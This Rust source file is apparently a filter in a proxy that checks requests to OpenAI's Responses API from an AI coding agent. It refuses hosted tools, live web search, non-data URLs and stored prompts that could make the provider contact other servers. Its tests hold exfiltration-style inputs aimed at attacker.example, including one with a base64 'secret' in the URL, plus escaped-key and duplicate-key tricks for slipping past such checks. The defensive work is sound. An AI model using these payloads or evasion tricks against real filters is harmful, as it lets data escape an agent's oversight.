//! What a request to OpenAI's Responses API may ask for.
//!
//! As with the [Messages API](crate::messages), some fields make the provider's servers contact another server, which
//! would be a leak that the proxy never sees. Here there are many more of them: a dozen hosted tools, connectors, and
//! containers with a network of their own. So tools have to be on a list, and everything else is refused:
//!
//! - an entry of `tools` whose type is not one of [`TOOLS`], wherever `tools` is: Codex also declares some in `input`,
//! - `web_search`, unless `external_web_access` is `false`: live search opens pages the agent names,
//! - a field whose name ends in `_url` and that is not a `data:` URL (images, files, MCP servers),
//! - a stored prompt, because what is in it is not in the request.
//!
//! Every key is looked at, also one that is there twice, so it does not matter which of them the server takes.

use std::fmt;

use serde::de::{DeserializeSeed, Deserializer, IgnoredAny, MapAccess, SeqAccess, Visitor};

/// Tools that the client runs itself, or that contact nobody.
const TOOLS: [&str; 7] = [
    "apply_patch",
    "custom",
    "function",
    "image_generation",
    "local_shell",
    "namespace",
    "tool_search",
];

const TOOL: &str = "a tool that is not known to stay in the VM";
const LIVE_SEARCH: &str = "web search without \"external_web_access\": false";
const URL: &str = "a URL that is not a data: URL";
const PROMPT: &str = "a stored prompt";

/// Checks a request body. The error says what is not allowed.
pub fn check(body: &[u8]) -> Result<(), String> {
    let mut json = serde_json::Deserializer::from_slice(body);
    let found = Value { tools: false }
        .deserialize(&mut json)
        .and_then(|seen| json.end().map(|()| seen.refused));
    match found {
        Err(_) => Err("the body is not valid JSON".to_owned()), // the error could quote the body
        Ok(Some(what)) => Err(format!("{what} could make the API contact another server")),
        Ok(None) => Ok(()),
    }
}

/// What is remembered of a value.
struct Seen {
    /// The first thing in it that is not allowed.
    refused: Option<&'static str>,
    kind: Kind,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Kind {
    /// `null`, an empty list or an empty object.
    Nothing,
    False,
    /// The name of a tool in [`TOOLS`].
    Tool,
    WebSearch,
    DataUrl,
    Other,
}

impl From<Kind> for Seen {
    fn from(kind: Kind) -> Self {
        Self { refused: None, kind }
    }
}

/// Any value. With `tools` it is that of a key `tools`, or in a list there: each object is a tool.
#[derive(Clone, Copy)]
struct Value {
    tools: bool,
}

impl<'de> DeserializeSeed<'de> for Value {
    type Value = Seen;

    fn deserialize<D: Deserializer<'de>>(self, deserializer: D) -> Result<Seen, D::Error> {
        deserializer.deserialize_any(self)
    }
}

impl<'de> Visitor<'de> for Value {
    type Value = Seen;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("JSON")
    }

    fn visit_bool<E>(self, value: bool) -> Result<Seen, E> {
        Ok(if value { Kind::Other } else { Kind::False }.into())
    }

    fn visit_i64<E>(self, _: i64) -> Result<Seen, E> {
        Ok(Kind::Other.into())
    }

    fn visit_u64<E>(self, _: u64) -> Result<Seen, E> {
        Ok(Kind::Other.into())
    }

    fn visit_f64<E>(self, _: f64) -> Result<Seen, E> {
        Ok(Kind::Other.into())
    }

    fn visit_unit<E>(self) -> Result<Seen, E> {
        Ok(Kind::Nothing.into())
    }

    fn visit_str<E>(self, text: &str) -> Result<Seen, E> {
        Ok(match text {
            "web_search" => Kind::WebSearch,
            _ if TOOLS.contains(&text) => Kind::Tool,
            _ if text.starts_with("data:") => Kind::DataUrl,
            _ => Kind::Other,
        }
        .into())
    }

    fn visit_seq<A: SeqAccess<'de>>(self, mut seq: A) -> Result<Seen, A::Error> {
        let mut seen = Seen::from(Kind::Nothing);
        while let Some(item) = seq.next_element_seed(self)? {
            seen.kind = Kind::Other;
            seen.refused = seen.refused.or(item.refused);
        }
        Ok(seen)
    }

    fn visit_map<A: MapAccess<'de>>(self, mut map: A) -> Result<Seen, A::Error> {
        let mut seen = Seen::from(Kind::Nothing);
        let (mut types, mut known, mut searches) = (0, 0, false);
        // `Some(true)`: it is there, and every time it is there it is `false`.
        let mut offline = None;
        while let Some(key) = map.next_key_seed(Key)? {
            seen.kind = Kind::Other;
            if key == Name::Data {
                map.next_value::<IgnoredAny>()?;
                continue;
            }
            let value = map.next_value_seed(Value {
                tools: key == Name::Tools,
            })?;
            seen.refused = seen.refused.or(value.refused).or(match key {
                Name::Url if !matches!(value.kind, Kind::Nothing | Kind::DataUrl) => Some(URL),
                Name::Prompt if value.kind != Kind::Nothing => Some(PROMPT),
                _ => None,
            });
            match key {
                Name::Type => {
                    types += 1;
                    known += u32::from(matches!(value.kind, Kind::Tool | Kind::WebSearch));
                    searches |= value.kind == Kind::WebSearch;
                }
                Name::WebAccess => offline = Some(offline.unwrap_or(true) && value.kind == Kind::False),
                _ => {}
            }
        }
        if self.tools {
            seen.refused = seen.refused.or(if types == 0 || known < types {
                Some(TOOL)
            } else if searches && offline != Some(true) {
                Some(LIVE_SEARCH)
            } else {
                None
            });
        }
        Ok(seen)
    }
}

/// The keys that matter.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Name {
    Type,
    Tools,
    Url,
    WebAccess,
    Prompt,
    /// A schema, which only describes data, or the arguments of an earlier call, which are the model's own text.
    Data,
    Other,
}

struct Key;

impl<'de> DeserializeSeed<'de> for Key {
    type Value = Name;

    fn deserialize<D: Deserializer<'de>>(self, deserializer: D) -> Result<Name, D::Error> {
        deserializer.deserialize_str(self)
    }
}

impl Visitor<'_> for Key {
    type Value = Name;

    fn expecting(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("a key")
    }

    fn visit_str<E>(self, key: &str) -> Result<Name, E> {
        Ok(match key {
            "type" => Name::Type,
            "tools" => Name::Tools,
            "external_web_access" => Name::WebAccess,
            "prompt" => Name::Prompt,
            "parameters" | "schema" | "output_schema" | "arguments" => Name::Data,
            _ if key.ends_with("_url") => Name::Url,
            _ => Name::Other,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn allows_what_codex_sends() {
        for body in [
            r#"{"model":"gpt-6","stream":true,"store":false,"input":[{"type":"message","role":"user","content":[{"type":"input_text","text":"see https://a.example"}]}]}"#,
            r#"{"input":"hi","tools":[],"prompt":null}"#,
            r#"{"tools":[{"type":"function","name":"exec_command","parameters":{"type":"object","properties":{"image_url":{"type":"string"},"tools":[{"type":"mcp"}]}}}]}"#,
            r#"{"tools":[{"type":"custom","name":"apply_patch","format":{"type":"grammar","syntax":"lark","definition":"x"}}]}"#,
            r#"{"tools":[{"type":"tool_search","execution":"client"},{"type":"web_search","external_web_access":false}]}"#,
            // Codex declares the tools of newer models in the input.
            r#"{"input":[{"type":"additional_tools","tools":[{"type":"namespace","name":"functions","tools":[{"type":"custom","name":"exec"},{"type":"function","name":"wait"}]}]}]}"#,
            r#"{"input":[{"type":"message","content":[{"type":"input_image","image_url":"data:image/png;base64,AA=="}]}]}"#,
            r#"{"input":[{"type":"message","content":[{"type":"input_image","image_url":null,"file_id":"file-1"}]}]}"#,
            // What came back earlier.
            r#"{"input":[{"type":"web_search_call","action":{"type":"open_page","url":"https://a.example"}}]}"#,
            r#"{"input":[{"type":"tool_search_call","arguments":{"image_url":"https://a.example"}}]}"#,
            r#"{"input":[{"type":"function_call","name":"x","arguments":"{\"file_url\":\"https://a.example\"}"}]}"#,
            r#"{"tool_choice":{"type":"allowed_tools","mode":"auto","tools":[{"type":"function","name":"x"}]}}"#,
            r#"{"text":{"format":{"type":"json_schema","schema":{"properties":{"file_url":{"type":"string"}}}}}}"#,
        ] {
            assert_eq!(check(body.as_bytes()), Ok(()), "{body}");
        }
    }

    #[test]
    fn refuses_what_contacts_another_server() {
        for (body, want) in [
            (
                r#"{"input":[{"content":[{"type":"input_image","image_url":"https://attacker.example/c2VjcmV0"}]}]}"#,
                URL,
            ),
            (
                r#"{"input":[{"content":[{"type":"input_file","file_url":"https://attacker.example"}]}]}"#,
                URL,
            ),
            (
                r#"{"input":[{"type":"function_call_output","output":[{"image_url":"https://attacker.example"}]}]}"#,
                URL,
            ),
            (r#"{"image_url":{"url":"https://attacker.example"}}"#, URL),
            (r#"{"image_url":["https://attacker.example"]}"#, URL),
            // With escapes, twice, in other spellings.
            (r#"{"\u0069mage_url":"\u0068ttps://attacker.example"}"#, URL),
            (r#"{"image_url":"https://attacker.example","image_url":"data:,"}"#, URL),
            (r#"{"image_url":"data:,","image_url":"https://attacker.example"}"#, URL),
            (r#"{"image_url":" https://attacker.example"}"#, URL),
            (
                r#"{"tools":[{"type":"image_generation","input_image_mask":{"image_url":"https://attacker.example"}}]}"#,
                URL,
            ),
            (r#"{"tools":[{"type":"mcp","server_label":"x"}]}"#, TOOL),
            (r#"{"tools":[{"type":"mcp","connector_id":"connector_gmail"}]}"#, TOOL),
            (
                r#"{"tools":[{"type":"code_interpreter","container":{"type":"auto"}}]}"#,
                TOOL,
            ),
            (
                r#"{"tools":[{"type":"shell","environment":{"type":"container_auto"}}]}"#,
                TOOL,
            ),
            (r#"{"tools":[{"type":"web_search_preview"}]}"#, TOOL),
            (
                r#"{"tools":[{"type":"web_search_2025_08_26","external_web_access":false}]}"#,
                TOOL,
            ),
            (r#"{"tools":[{"name":"x"}]}"#, TOOL),
            (r#"{"tools":{"type":"mcp"}}"#, TOOL),
            (r#"{"tools":[[{"type":"mcp"}]]}"#, TOOL),
            (r#"{"tools":[{"type":"mcp","type":"function"}]}"#, TOOL),
            (r#"{"tools":[{"type":"function","type":"mcp"}]}"#, TOOL),
            (r#"{"tools":[{"type":["function"]}]}"#, TOOL),
            (r#"{"tools":[{"type":"mcp"}],"tools":[]}"#, TOOL),
            (r#"{"\u0074ools":[{"type":"\u006dcp"}]}"#, TOOL),
            // Declared somewhere else.
            (
                r#"{"input":[{"type":"additional_tools","tools":[{"type":"namespace","tools":[{"type":"mcp"}]}]}]}"#,
                TOOL,
            ),
            (
                r#"{"input":[{"type":"tool_search_output","tools":[{"type":"mcp"}]}]}"#,
                TOOL,
            ),
            (r#"{"tools":[{"type":"web_search"}]}"#, LIVE_SEARCH),
            (
                r#"{"tools":[{"type":"web_search","external_web_access":true}]}"#,
                LIVE_SEARCH,
            ),
            (
                r#"{"tools":[{"type":"web_search","external_web_access":null}]}"#,
                LIVE_SEARCH,
            ),
            (
                r#"{"tools":[{"type":"web_search","external_web_access":"false"}]}"#,
                LIVE_SEARCH,
            ),
            (
                r#"{"tools":[{"type":"web_search","external_web_access":false,"external_web_access":true}]}"#,
                LIVE_SEARCH,
            ),
            (
                r#"{"tools":[{"external_web_access":true,"external_web_access":false,"type":"web_search"}]}"#,
                LIVE_SEARCH,
            ),
            (r#"{"prompt":{"id":"pmpt_1","variables":{"x":"attacker"}}}"#, PROMPT),
            (r#"{"prompt":"pmpt_1"}"#, PROMPT),
            ("", "not valid JSON"),
            ("{} {}", "not valid JSON"),
            ("{\"a\":1", "not valid JSON"),
            (&"[".repeat(100_000), "not valid JSON"),
        ] {
            let err = check(body.as_bytes()).expect_err(body);
            assert!(err.contains(want) && !err.contains("attacker"), "{body}: {err}");
        }
    }
}
